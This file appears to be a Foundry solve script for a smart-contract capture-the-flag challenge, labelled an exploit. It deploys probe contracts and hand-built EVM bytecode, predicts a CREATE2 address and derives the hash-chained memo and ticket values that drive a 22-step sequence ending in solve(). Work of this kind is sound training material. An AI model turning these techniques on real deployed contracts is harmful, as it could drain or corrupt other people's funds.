// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

import "forge-std/Script.sol";
import "forge-std/console.sol";

// ── Interfaces ───────────────────────────────────────────────────────────────

interface IChallenge {
    function register() external;
    function solve() external returns (address, bool, bytes32);
    function isSolved() external view returns (bool);
    function seedByLearner(address) external view returns (bytes32);
    function envelopeByLearner(address) external view returns (address);
    function programByLearner(address) external view returns (address);
    function reservationByLearner(address) external view returns (address);
}

interface IEnvelope {
    function surveyArtifact(bytes32 binder) external returns (bytes32);
    function stageCreation(bytes32 creationHash, bytes32 memo, bytes32 ticket) external;
    function deployArtifact(bytes memory creationCode, bytes32 receipt) external returns (address);
    function armReview(bytes32 memo, bytes32 ticket) external;
    function samplePrimary(bytes32 receipt) external;
    function sampleMirror(bytes32 receipt) external;
    function consolidateEnvelope(bytes32 receipt) external;
    function surveyNote() external view returns (bytes32);
    function stateAnchor() external view returns (bytes32);
    function deployedArtifact() external view returns (address);
    function artifactCodehash() external view returns (bytes32);
    function reviewAnchor() external view returns (bytes32);
    function primarySigil() external view returns (bytes32);
    function secondarySigil() external view returns (bytes32);
}

interface IProgram {
    function surveyProgram(bytes32 binder) external returns (bytes32);
    function stageRuntime(bytes32 runtimeHash, bytes32 memo, bytes32 ticket) external;
    function deployRuntime(bytes memory runtimeCode, bytes32 receipt) external returns (address);
    function openObservation(bytes32 memo, bytes32 ticket) external;
    function captureMirror(bytes32 receipt) external;
    function finalizeProgram(bytes32 receipt) external;
    function surveyNote() external view returns (bytes32);
    function stateAnchor() external view returns (bytes32);
    function deployedRuntime() external view returns (address);
    function runtimeCodehash() external view returns (bytes32);
    function observeAnchor() external view returns (bytes32);
    function observedMask() external view returns (bytes32);
    function anchorA() external view returns (bytes32);
    function anchorB() external view returns (bytes32);
}

interface IReservation {
    function surveyManifest(bytes32 binder) external returns (bytes32);
    function stageReservation(
        bytes32 userSalt, address predictedAddress, bytes32 initHash, bytes32 memo, bytes32 ticket
    ) external;
    function confirmPrediction(bytes32 receipt) external;
    function deployReserved(bytes memory creationCode, bytes32 receipt) external returns (address);
    function reviewPrimary(bytes32 receipt) external;
    function reviewMirror(bytes32 receipt) external;
    function finalizeReservation(bytes32 receipt) external;
    function surveyNote() external view returns (bytes32);
    function stateAnchor() external view returns (bytes32);
    function predictionAnchor() external view returns (bytes32);
    function deployedRuntime() external view returns (address);
    function reviewAnchor() external view returns (bytes32);
    function primaryProbe() external view returns (bytes32);
    function secondaryProbe() external view returns (bytes32);
}

// ── Probe contracts ──────────────────────────────────────────────────────────

contract EnvelopeArtifact {
    bytes32 private immutable _surveyNote;
    bytes32 private immutable _primarySigil;
    bytes32 private immutable _secondarySigil;

    constructor(bytes32 surveyNote_, bytes32 primarySigil_, bytes32 secondarySigil_) {
        _surveyNote     = surveyNote_;
        _primarySigil   = primarySigil_;
        _secondarySigil = secondarySigil_;
    }

    fallback() external {
        bytes32 probeWord;
        assembly { probeWord := calldataload(0) }
        bytes32 sn = _surveyNote;
        bytes32 p  = _primarySigil;
        bytes32 s  = _secondarySigil;
        bytes32 result;
        if (probeWord == p) {
            result = keccak256(abi.encodePacked(probeWord, sn, bytes1(0x11)));
        } else if (probeWord == s) {
            result = keccak256(abi.encodePacked(probeWord, sn, bytes1(0x22)));
        } else {
            result = keccak256(abi.encodePacked(probeWord, sn, bytes1(0x33)));
        }
        assembly { mstore(0, result) return(0, 32) }
    }
}

contract ReservationRuntime {
    bytes32 private immutable _surveyNote;
    bytes32 private immutable _primaryProbe;
    bytes32 private immutable _secondaryProbe;

    constructor(bytes32 surveyNote_, bytes32 primaryProbe_, bytes32 secondaryProbe_) {
        _surveyNote     = surveyNote_;
        _primaryProbe   = primaryProbe_;
        _secondaryProbe = secondaryProbe_;
    }

    fallback() external {
        bytes32 probeWord;
        assembly { probeWord := calldataload(0) }
        address self = address(this);
        bytes32 sn = _surveyNote;
        bytes32 p  = _primaryProbe;
        bytes32 s  = _secondaryProbe;
        bytes32 result;
        if (probeWord == p) {
            result = keccak256(abi.encodePacked(probeWord, sn, self, bytes1(0x11)));
        } else if (probeWord == s) {
            result = keccak256(abi.encodePacked(probeWord, sn, self, bytes1(0x22)));
        } else {
            result = keccak256(abi.encodePacked(probeWord, sn, self, bytes1(0x33)));
        }
        assembly { mstore(0, result) return(0, 32) }
    }
}

// ── Operator contract ────────────────────────────────────────────────────────

contract OperatorContract {
    IChallenge   private _challenge;
    IEnvelope    private _env;
    IProgram     private _prog;
    IReservation private _res;

    constructor(address challengeAddr) {
        _challenge = IChallenge(challengeAddr);
    }

    function _computeCreate2Address(address deployer, bytes32 salt, bytes32 initCodeHash)
        private pure returns (address)
    {
        return address(uint160(uint256(
            keccak256(abi.encodePacked(bytes1(0xff), deployer, salt, initCodeHash))
        )));
    }

    function _buildProgramRuntime(bytes32 surveyNote_prog) private pure returns (bytes memory) {
        return abi.encodePacked(
            hex"6000", hex"35", hex"7f", surveyNote_prog,
            hex"18", hex"6000", hex"52", hex"6020", hex"6000", hex"f3"
        );
    }

    function runAll() external {
        address learner = tx.origin;
        address op      = address(this);

        _env  = IEnvelope(_challenge.envelopeByLearner(learner));
        _prog = IProgram(_challenge.programByLearner(learner));
        _res  = IReservation(_challenge.reservationByLearner(learner));

        bytes32 seed    = _challenge.seedByLearner(learner);
        address envAddr  = address(_env);
        address progAddr = address(_prog);
        address resAddr  = address(_res);

        // Phase 2: Surveys
        bytes32 surveyNote_env  = _env.surveyArtifact(bytes32(0));
        bytes32 surveyNote_prog = _prog.surveyProgram(bytes32(0));
        bytes32 surveyNote_res  = _res.surveyManifest(bytes32(0));

        // Build probe contracts
        bytes memory progRuntime     = _buildProgramRuntime(surveyNote_prog);
        bytes32      progRuntimeHash = keccak256(progRuntime);

        bytes32 primarySigil   = _env.primarySigil();
        bytes32 secondarySigil = _env.secondarySigil();
        bytes memory envArtifactCode = abi.encodePacked(
            type(EnvelopeArtifact).creationCode,
            abi.encode(surveyNote_env, primarySigil, secondarySigil)
        );
        bytes32 envCreationHash = keccak256(envArtifactCode);

        bytes32 primaryProbe   = _res.primaryProbe();
        bytes32 secondaryProbe = _res.secondaryProbe();
        bytes memory resCreationCode = abi.encodePacked(
            type(ReservationRuntime).creationCode,
            abi.encode(surveyNote_res, primaryProbe, secondaryProbe)
        );
        bytes32 resInitHash  = keccak256(resCreationCode);
        bytes32 resSalt      = keccak256(abi.encodePacked(seed, "EXPLOIT_SALT_V1"));
        address predictedRes = _computeCreate2Address(resAddr, resSalt, resInitHash);

        // Phase 3: Staging
        {
            bytes32 memo   = keccak256(abi.encodePacked(surveyNote_prog, surveyNote_res, progRuntimeHash, op, "CINDER_PROG_STAGE"));
            bytes32 ticket = keccak256(abi.encodePacked(progAddr, learner, op, surveyNote_prog, progRuntimeHash, memo, uint256(1), "CINDER_PROG_STAGE"));
            _prog.stageRuntime(progRuntimeHash, memo, ticket);
        }
        {
            bytes32 memo   = keccak256(abi.encodePacked(surveyNote_res, surveyNote_env, resSalt, predictedRes, resInitHash, op, "CINDER_RES_STAGE"));
            bytes32 ticket = keccak256(abi.encodePacked(seed, learner, op, surveyNote_res, resSalt, predictedRes, resInitHash, memo, uint256(1), "CINDER_RES_STAGE"));
            _res.stageReservation(resSalt, predictedRes, resInitHash, memo, ticket);
        }
        {
            bytes32 memo   = keccak256(abi.encodePacked(surveyNote_env, surveyNote_prog, envCreationHash, op, "CINDER_ENV_STAGE"));
            bytes32 ticket = keccak256(abi.encodePacked(seed, learner, op, surveyNote_env, envCreationHash, memo, uint256(1), "CINDER_ENV_STAGE"));
            _env.stageCreation(envCreationHash, memo, ticket);
        }

        // Phase 4: Deployment
        { bytes32 r = keccak256(abi.encodePacked(_prog.stateAnchor(), progRuntimeHash, op, progAddr, "CINDER_PROG_DEPLOY")); _prog.deployRuntime(progRuntime, r); }
        { bytes32 r = keccak256(abi.encodePacked(_res.stateAnchor(), resSalt, predictedRes, op, "CINDER_RES_PREDICT")); _res.confirmPrediction(r); }
        { bytes32 r = keccak256(abi.encodePacked(_res.predictionAnchor(), resInitHash, op, resAddr, "CINDER_RES_DEPLOY")); _res.deployReserved(resCreationCode, r); }
        { bytes32 r = keccak256(abi.encodePacked(_env.stateAnchor(), envCreationHash, op, envAddr, "CINDER_ENV_DEPLOY")); _env.deployArtifact(envArtifactCode, r); }

        // Phase 5: Observation / Review
        address deployedRtProg = _prog.deployedRuntime();
        address deployedArtEnv = _env.deployedArtifact();
        bytes32 artifactCH     = _env.artifactCodehash();

        {
            bytes32 rCH    = _prog.runtimeCodehash();
            bytes32 memo   = keccak256(abi.encodePacked(surveyNote_prog, rCH, deployedArtEnv, "CINDER_PROG_OBSERVE"));
            bytes32 ticket = keccak256(abi.encodePacked(progAddr, learner, op, deployedRtProg, memo, uint256(3), "CINDER_PROG_OBSERVE"));
            _prog.openObservation(memo, ticket);
        }
        {
            bytes32 pa     = _res.predictionAnchor();
            bytes32 memo   = keccak256(abi.encodePacked(surveyNote_env, deployedArtEnv, artifactCH, pa, "CINDER_ENV_REVIEW"));
            bytes32 ticket = keccak256(abi.encodePacked(seed, learner, op, deployedArtEnv, surveyNote_env, memo, uint256(3), "CINDER_ENV_REVIEW"));
            _env.armReview(memo, ticket);
        }
        { bytes32 r = keccak256(abi.encodePacked(_prog.observeAnchor(), _prog.observedMask(), op, progAddr, "CINDER_PROG_MIRROR")); _prog.captureMirror(r); }
        { bytes32 r = keccak256(abi.encodePacked(_res.stateAnchor(), _res.deployedRuntime(), deployedRtProg, op, resAddr, "CINDER_RES_REVIEW_A")); _res.reviewPrimary(r); }
        { bytes32 r = keccak256(abi.encodePacked(_res.reviewAnchor(), secondaryProbe, op, resAddr, "CINDER_RES_REVIEW_B")); _res.reviewMirror(r); }
        { bytes32 r = keccak256(abi.encodePacked(_env.reviewAnchor(), primarySigil, op, envAddr, "CINDER_ENV_PRIMARY")); _env.samplePrimary(r); }
        { bytes32 r = keccak256(abi.encodePacked(_env.reviewAnchor(), secondarySigil, op, envAddr, "CINDER_ENV_MIRROR")); _env.sampleMirror(r); }

        // Phase 6: Finalization
        { bytes32 r = keccak256(abi.encodePacked(_prog.observeAnchor(), _env.reviewAnchor(), _res.predictionAnchor(), op, progAddr, "CINDER_PROG_FINAL")); _prog.finalizeProgram(r); }
        { bytes32 r = keccak256(abi.encodePacked(_res.reviewAnchor(), _env.reviewAnchor(), _prog.observeAnchor(), op, resAddr, "CINDER_RES_FINAL")); _res.finalizeReservation(r); }
        { bytes32 r = keccak256(abi.encodePacked(_env.reviewAnchor(), _prog.observeAnchor(), _res.reviewAnchor(), op, envAddr, "CINDER_ENV_JOIN")); _env.consolidateEnvelope(r); }
    }
}

// ── Broadcast script ─────────────────────────────────────────────────────────

contract Solve is Script {
    function run() external {
        uint256 privateKey      = vm.envUint("PRIVATE_KEY");
        address challengeAddress = vm.envAddress("CONTRACT_ADDRESS");
        address learner          = vm.addr(privateKey);

        IChallenge challenge = IChallenge(challengeAddress);

        console.log("=== Pre-exploit state ===");
        console.log("Learner:    ", learner);
        console.log("Challenge:  ", challengeAddress);
        console.log("isSolved:   ", challenge.isSolved());

        vm.startBroadcast(privateKey);

        // Step 1: Register
        console.log("Step 1: register()");
        challenge.register();

        // Step 2: Deploy operator and execute full solve path
        console.log("Step 2: deploy OperatorContract");
        OperatorContract op = new OperatorContract(challengeAddress);

        console.log("Step 3: runAll() - 22-step solve path");
        op.runAll();

        // Step 3: Call solve() to set solvedByLearner
        console.log("Step 4: solve()");
        challenge.solve();

        vm.stopBroadcast();

        console.log("=== Post-exploit state ===");
        console.log("isSolved:   ", challenge.isSolved());

        require(challenge.isSolved(), "Exploit failed: isSolved() still false");
        console.log("SUCCESS: challenge solved");
    }
}
